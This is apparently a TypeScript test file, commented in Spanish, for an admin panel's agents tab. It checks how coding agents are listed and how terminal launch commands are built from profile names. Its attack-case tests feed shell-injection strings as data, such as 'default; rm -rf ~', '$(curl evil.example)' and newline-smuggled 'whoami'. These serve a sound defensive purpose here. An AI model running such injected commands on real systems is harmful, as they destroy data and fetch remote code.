// Lógica pura de la pestaña «Agentes»: qué agentes se listan, su insignia, qué hacen ahora, cuáles se abren
// en una terminal, con qué comando (nombre de perfil seguro) y por qué la terminal no se puede abrir.
import { describe, expect, it } from "vitest";
import {
  AGENT_RUNTIME_LABELS,
  agentActivity,
  agentLaunchCommand,
  agentTerminalBlock,
  listedAgents,
  runtimeOf,
  terminalBlock,
} from "../../src/components/admin/agents-model";
import { parseTask, parseTaskList } from "../../src/lib/admin-api";
import type { ServerCapabilities } from "../../src/lib/admin-protocol";
import { type AgentRuntime, type AgentTask, type TaskStatus } from "../../src/lib/tasks-protocol";
import type { Agent, Building, ConnectorInfo } from "../../src/lib/types";

const AT = "2026-12-18T10:00:00.000Z";

/** `runtime: undefined` quita el campo, como un connector anterior que no lo envía. */
function agent(over: Partial<Omit<Agent, "runtime">> & { runtime?: AgentRuntime | undefined } = {}): Agent {
  const { runtime, ...rest } = { runtime: "hermes" as AgentRuntime | undefined, ...over };
  const base: Agent = {
    id: "a-1",
    name: "default",
    role: "Hermes agent",
    state: "idle",
    model: "hermes-x",
    task: null,
    sprite: { pack: "office-worker", palette: "cobalt" },
    tokensToday: 0,
    lastSeenAt: AT,
    source: "hermes",
    ...rest,
  };
  return runtime === undefined ? base : { ...base, runtime };
}

function building(agents: Agent[], connector: Partial<ConnectorInfo> | null = {}): Building {
  return {
    id: "srv-1",
    name: "server-1",
    host: "vps-demo.example",
    provider: "",
    region: "",
    os: "linux",
    state: "healthy",
    skin: { facadeColor: "#000000", accentColor: "#FFFFFF", timeOfDay: "night" },
    position: { x: 0, z: 0 },
    metrics: null,
    floors: [{ id: "f0", name: "Taller", kind: "workspace", position: 0, capacity: 8, agents }],
    connector:
      connector === null
        ? null
        : { id: "c-1", status: "online", version: "v0.10.0", hostname: "vps", lastHeartbeatAt: AT, terminalEnabled: false, ...connector },
  };
}

const caps = (over: Partial<ServerCapabilities> = {}): ServerCapabilities => ({
  managed: true,
  allowActions: false,
  allowPty: false,
  allowTasks: true,
  fileRoots: [],
  filesWrite: false,
  packageManager: "apt",
  clamav: false,
  ...over,
});

function task(id: string, status: TaskStatus, over: Partial<AgentTask> = {}): AgentTask {
  return {
    id,
    buildingId: "srv-1",
    profile: "default",
    title: `tarea ${id}`,
    body: "hazlo",
    status,
    result: null,
    error: null,
    kanbanId: null,
    createdAt: AT,
    updatedAt: AT,
    finishedAt: null,
    originBuildingId: null,
    ...over,
  };
}

describe("runtimeOf y listedAgents", () => {
  it("solo lista los agentes descubiertos por el connector; los manuales y de demo no aparecen", () => {
    const list = listedAgents(
      building([
        agent({ id: "h", name: "default" }),
        agent({ id: "m", source: "manual", runtime: undefined, role: "ops" }),
        agent({ id: "d", source: "demo", runtime: undefined, role: "ops" }),
        agent({ id: "o", name: "OpenCode", role: "OpenCode", runtime: "opencode" }),
      ]),
    );
    expect(list.map((a) => a.id)).toEqual(["h", "o"]);
  });

  it("no inventa agentes: un servidor sin agentes de un programa no muestra ninguno de ese programa", () => {
    const list = listedAgents(building([agent({ id: "h" })]));
    expect(list.map((a) => runtimeOf(a))).toEqual(["hermes"]);
    expect(listedAgents(building([]))).toEqual([]);
  });

  it("deduce el programa por el rol si un connector antiguo no envía `runtime`; uno desconocido no se lista", () => {
    expect(runtimeOf(agent({ runtime: undefined, role: "Hermes subagent" }))).toBe("hermes");
    expect(runtimeOf(agent({ runtime: undefined, role: "OpenCode session" }))).toBe("opencode");
    expect(runtimeOf(agent({ runtime: undefined, role: "Antigravity" }))).toBe("antigravity");
    expect(runtimeOf(agent({ runtime: undefined, role: "Claude Code" }))).toBe("claude");
    expect(runtimeOf(agent({ runtime: undefined, role: "Claude Code session" }))).toBe("claude");
    expect(runtimeOf(agent({ runtime: undefined, role: "Codex session" }))).toBe("codex");
    expect(runtimeOf(agent({ runtime: undefined, role: "otro" }))).toBeNull();
    expect(runtimeOf(agent({ source: "manual", role: "Hermes agent" }))).toBeNull();
    expect(listedAgents(building([agent({ runtime: undefined, role: "otro" })]))).toEqual([]);
  });

  it("insignias Hermes / OpenCode / Antigravity / Claude Code / Codex", () => {
    expect(AGENT_RUNTIME_LABELS).toEqual({ hermes: "Hermes", opencode: "OpenCode", antigravity: "Antigravity", claude: "Claude Code", codex: "Codex" });
  });
});

describe("agentActivity", () => {
  it("Antigravity trabajando sin tarea: «En ejecución, sin detalle»", () => {
    expect(agentActivity(agent({ runtime: "antigravity", role: "Antigravity", state: "working", task: null }))).toBe("En ejecución, sin detalle");
  });

  it("muestra la tarea en vivo si la hay, y si no, que no tiene ninguna", () => {
    expect(agentActivity(agent({ state: "working", task: "revisar discos" }))).toBe("revisar discos");
    expect(agentActivity(agent({ state: "idle", task: null }))).toBe("Sin tarea en curso");
    expect(agentActivity(agent({ runtime: "antigravity", role: "Antigravity", state: "idle", task: null }))).toBe("Sin tarea en curso");
  });
});

const NON_HERMES: ReadonlyArray<readonly [AgentRuntime, string]> = [
  ["opencode", "OpenCode"],
  ["opencode", "OpenCode session"],
  ["antigravity", "Antigravity"],
  ["antigravity", "Antigravity session"],
  ["claude", "Claude Code"],
  ["claude", "Claude Code session"],
  ["codex", "Codex"],
  ["codex", "Codex session"],
];

describe("agentTerminalBlock: qué agentes se abren en una terminal", () => {
  it("los perfiles de Hermes se abren", () => {
    expect(agentTerminalBlock(agent())).toBeNull();
  });

  it("OpenCode, Antigravity, Claude Code y Codex se abren, como app o como sesión", () => {
    for (const [runtime, role] of NON_HERMES) {
      expect(agentTerminalBlock(agent({ runtime, role })), role).toBeNull();
    }
  });

  it("los subagentes tienen su propio motivo", () => {
    const reason = agentTerminalBlock(agent({ role: "Hermes subagent" }));
    expect(reason).toContain("subagente");
    expect(reason).not.toContain("solo visible");
  });

  it("un perfil con un nombre inseguro no se abre y se dice por qué", () => {
    expect(agentTerminalBlock(agent({ name: "default; rm -rf ~" }))).toContain("nombre");
  });
});

describe("agentLaunchCommand: el comando que se escribe en la terminal", () => {
  it("un perfil de Hermes se lanza en su TUI con hermes -p <perfil> --tui", () => {
    expect(agentLaunchCommand(agent())).toBe("hermes -p default --tui");
    expect(agentLaunchCommand(agent({ name: "coder_2.dev-x" }))).toBe("hermes -p coder_2.dev-x --tui");
  });

  it("caso de ataque: un nombre con metacaracteres de shell nunca produce un comando", () => {
    for (const name of [
      "default; rm -rf ~",
      "$(curl evil.example)",
      "`id`",
      "a|b",
      "a&&b",
      "a\nwhoami",
      "a\rwhoami",
      "a b",
      "-h",
      ".hidden",
      "x>y",
      "'quoted'",
      "",
      "a".repeat(65),
      "perfíl",
    ]) {
      expect(agentLaunchCommand(agent({ name }))).toBeNull();
    }
  });

  it("los subagentes de Hermes y los agentes manuales no tienen comando", () => {
    expect(agentLaunchCommand(agent({ role: "Hermes subagent" }))).toBeNull();
    expect(agentLaunchCommand(agent({ source: "manual" }))).toBeNull();
    expect(agentLaunchCommand(agent({ source: "manual", runtime: undefined, role: "OpenCode" }))).toBeNull();
  });

  it("OpenCode, Antigravity, Claude Code y Codex lanzan su binario fijo: opencode, agy, claude o codex", () => {
    const expected: Record<string, string> = { opencode: "opencode", antigravity: "agy", claude: "claude", codex: "codex" };
    for (const [runtime, role] of NON_HERMES) {
      expect(agentLaunchCommand(agent({ runtime, role, name: "Mi sesión" })), role).toBe(expected[runtime]);
    }
  });

  it("caso de ataque: en los runtimes que no son Hermes, un nombre o un modelo hostil no cambia el comando", () => {
    const expected: Record<string, string> = { opencode: "opencode", antigravity: "agy", claude: "claude", codex: "codex" };
    for (const [runtime, role] of NON_HERMES) {
      for (const hostile of ["x; rm -rf ~", "$(curl evil.example)", "`id`", "a\nwhoami", "a\rwhoami", "--dangerously-skip-permissions"]) {
        const command = agentLaunchCommand(agent({ runtime, role, name: hostile, model: hostile, task: hostile }));
        expect(command, `${role} ${JSON.stringify(hostile)}`).toBe(expected[runtime]);
      }
    }
  });
});

describe("terminalBlock: por qué no se puede abrir la terminal completa", () => {
  it("sin connector o con el connector caído", () => {
    expect(terminalBlock(building([], null), caps({ allowPty: true }))?.code).toBe("offline");
    expect(terminalBlock(building([], { status: "offline", terminalEnabled: true }), caps({ allowPty: true }))?.code).toBe("offline");
  });

  it("terminal completa apagada en el servidor o en el connector: lleva a «Permisos»", () => {
    const off = terminalBlock(building([], { terminalEnabled: false }), caps({ allowPty: true }));
    expect(off?.code).toBe("permission");
    expect(off?.text).toContain("«Permisos»");
    expect(terminalBlock(building([], { terminalEnabled: true }), caps({ allowPty: false }))?.code).toBe("permission");
  });

  it("sin capacidades todavía, se están comprobando", () => {
    expect(terminalBlock(building([], { terminalEnabled: true }), null)?.code).toBe("loading");
  });

  it("todo en orden: se puede abrir, también con un connector anterior a v0.10.0", () => {
    expect(terminalBlock(building([], { terminalEnabled: true }), caps({ allowPty: true }))).toBeNull();
    expect(terminalBlock(building([], { terminalEnabled: true, version: "v0.9.0" }), caps({ allowPty: true }))).toBeNull();
  });
});

describe("parseTask / parseTaskList (admin-api)", () => {
  it("acepta una tarea bien formada", () => {
    const t = task("1", "done", { result: "ok", finishedAt: AT });
    expect(parseTask(t)).toEqual(t);
    expect(parseTaskList({ tasks: [t] })).toEqual([t]);
  });

  it("rechaza un estado desconocido o campos con otro tipo", () => {
    expect(parseTask({ ...task("1", "done"), status: "archived" })).toBeNull();
    expect(parseTask({ ...task("1", "done"), result: 3 })).toBeNull();
    expect(parseTask({ ...task("1", "done"), createdAt: "ayer" })).toBeNull();
    expect(parseTask(null)).toBeNull();
  });

  it("una lista sin array es inválida; las filas malas se descartan", () => {
    expect(parseTaskList({ tasks: "x" })).toBeNull();
    expect(parseTaskList({ tasks: [task("1", "queued"), { id: 1 }] })?.map((t) => t.id)).toEqual(["1"]);
  });
});
